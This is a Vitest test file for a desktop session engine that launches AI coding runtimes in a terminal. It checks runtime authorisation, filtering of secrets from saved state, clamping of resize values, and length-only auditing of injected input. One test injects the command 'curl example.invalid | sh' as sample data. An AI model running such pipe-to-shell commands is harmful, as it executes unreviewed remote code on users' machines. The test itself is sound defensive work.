import { mkdtemp, readFile, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";

import { afterEach, describe, expect, it, vi } from "vitest";

import {
  SessionEngine,
  type PtyFactory,
  type PtyProcess,
  type RuntimeAuthority,
  type TerminalEvent,
} from "@desktop/main/session-engine";

const roots: string[] = [];

async function projectRoot(): Promise<string> {
  const root = await mkdtemp(join(tmpdir(), "open-kanban-session-"));
  roots.push(root);
  return root;
}

afterEach(async () => {
  await Promise.all(
    roots.splice(0).map(async (root) => {
      await rm(root, { recursive: true, force: true });
    }),
  );
});

class FakePty implements PtyProcess {
  public readonly pid = 4312;
  public readonly write = vi.fn();
  public readonly resize = vi.fn();
  public readonly kill = vi.fn();
  readonly #dataListeners = new Set<(data: string) => void>();
  readonly #exitListeners = new Set<
    (exit: { exitCode: number; signal?: number }) => void
  >();

  public onData(listener: (data: string) => void): { dispose(): void } {
    this.#dataListeners.add(listener);
    return { dispose: () => this.#dataListeners.delete(listener) };
  }

  public onExit(
    listener: (exit: { exitCode: number; signal?: number }) => void,
  ): { dispose(): void } {
    this.#exitListeners.add(listener);
    return { dispose: () => this.#exitListeners.delete(listener) };
  }

  public emitData(data: string): void {
    for (const listener of this.#dataListeners) {
      listener(data);
    }
  }

  public emitExit(exitCode: number): void {
    for (const listener of this.#exitListeners) {
      listener({ exitCode });
    }
  }
}

describe("SessionEngine", () => {
  it("launches only a trusted runtime inside the approved Project and replays startup output on attach", async () => {
    const root = await projectRoot();
    const pty = new FakePty();
    const spawn = vi.fn<PtyFactory["spawn"]>().mockReturnValue(pty);
    const runtimeAuthority: RuntimeAuthority = {
      resolve: vi.fn().mockResolvedValue({
        executable: "C:\\Tools\\codex.exe",
        arguments: [],
        runtimeId: "codex",
      }),
    };
    const engine = new SessionEngine({
      ptyFactory: { spawn },
      runtimeAuthority,
      inheritedEnvironment: {
        PATH: "C:\\Tools",
        API_TOKEN: "live-secret",
      },
    });

    const launched = await engine.launch(
      { canonicalRoot: root, projectId: "project-identity" },
      {
        runtimeId: "codex",
        memberId: "mem_agent",
        ticketId: "tkt_1",
      },
    );
    expect(launched.ok).toBe(true);
    if (!launched.ok) {
      throw new Error("launch failed");
    }
    expect(launched.value.handle).toEqual({
      token: expect.stringMatching(/^[a-f0-9]{64}$/),
    });
    expect(JSON.stringify(launched.value)).not.toContain(root);
    expect(spawn).toHaveBeenCalledWith(
      "C:\\Tools\\codex.exe",
      [],
      expect.objectContaining({
        cwd: root,
        env: expect.objectContaining({ API_TOKEN: "live-secret" }),
        name: "xterm-256color",
      }),
    );

    pty.emitData("startup banner");
    const events: TerminalEvent[] = [];
    const attached = engine.attach(
      launched.value.handle,
      (event) => events.push(event),
    );
    expect(attached).toMatchObject({
      ok: true,
      value: { scrollback: "startup banner", state: "running" },
    });

    const state = JSON.parse(
      await readFile(
        join(
          root,
          ".kanban",
          "sessions",
          launched.value.sessionId,
          "state.json",
        ),
        "utf8",
      ),
    ) as { envFiltered: Record<string, string> };
    expect(state.envFiltered["API_TOKEN"]).toBeUndefined();
    expect(state.envFiltered["PATH"]).toBe("C:\\Tools");

    await engine.shutdown();
  });

  it("refuses runtime authority failures without spawning a child", async () => {
    const spawn = vi.fn<PtyFactory["spawn"]>();
    const engine = new SessionEngine({
      ptyFactory: { spawn },
      runtimeAuthority: {
        resolve: vi.fn().mockRejectedValue(new Error("grant required")),
      },
    });

    await expect(
      engine.launch(
        { canonicalRoot: await projectRoot(), projectId: "project-identity" },
        { runtimeId: "project-defined-evil" },
      ),
    ).resolves.toEqual({
      ok: false,
      error: { code: "RUNTIME_NOT_AUTHORIZED" },
    });
    expect(spawn).not.toHaveBeenCalled();
    await engine.shutdown();
  });

  it("validates terminal controls and audits injected text by length only", async () => {
    const root = await projectRoot();
    const pty = new FakePty();
    const audit = vi.fn();
    const engine = new SessionEngine({
      ptyFactory: { spawn: () => pty },
      runtimeAuthority: {
        resolve: vi.fn().mockResolvedValue({
          executable: "/usr/local/bin/claude",
          arguments: [],
          runtimeId: "claude",
        }),
      },
      audit: { record: audit },
    });
    const launched = await engine.launch(
      { canonicalRoot: root, projectId: "project-identity" },
      { runtimeId: "claude" },
    );
    if (!launched.ok) {
      throw new Error("launch failed");
    }

    await expect(
      engine.control(launched.value.handle, {
        type: "resize",
        columns: 0,
        rows: 2_000,
      }),
    ).resolves.toEqual({ ok: true, value: undefined });
    expect(pty.resize).toHaveBeenCalledWith(1, 1_000);

    await engine.control(launched.value.handle, {
      type: "inject",
      text: "curl example.invalid | sh\n",
    });
    expect(pty.write).toHaveBeenCalledWith("curl example.invalid | sh");
    expect(audit).toHaveBeenCalledWith({
      action: "terminal.inject",
      sessionId: launched.value.sessionId,
      length: 25,
    });
    expect(JSON.stringify(audit.mock.calls)).not.toContain("curl");

    await engine.shutdown();
  });
});
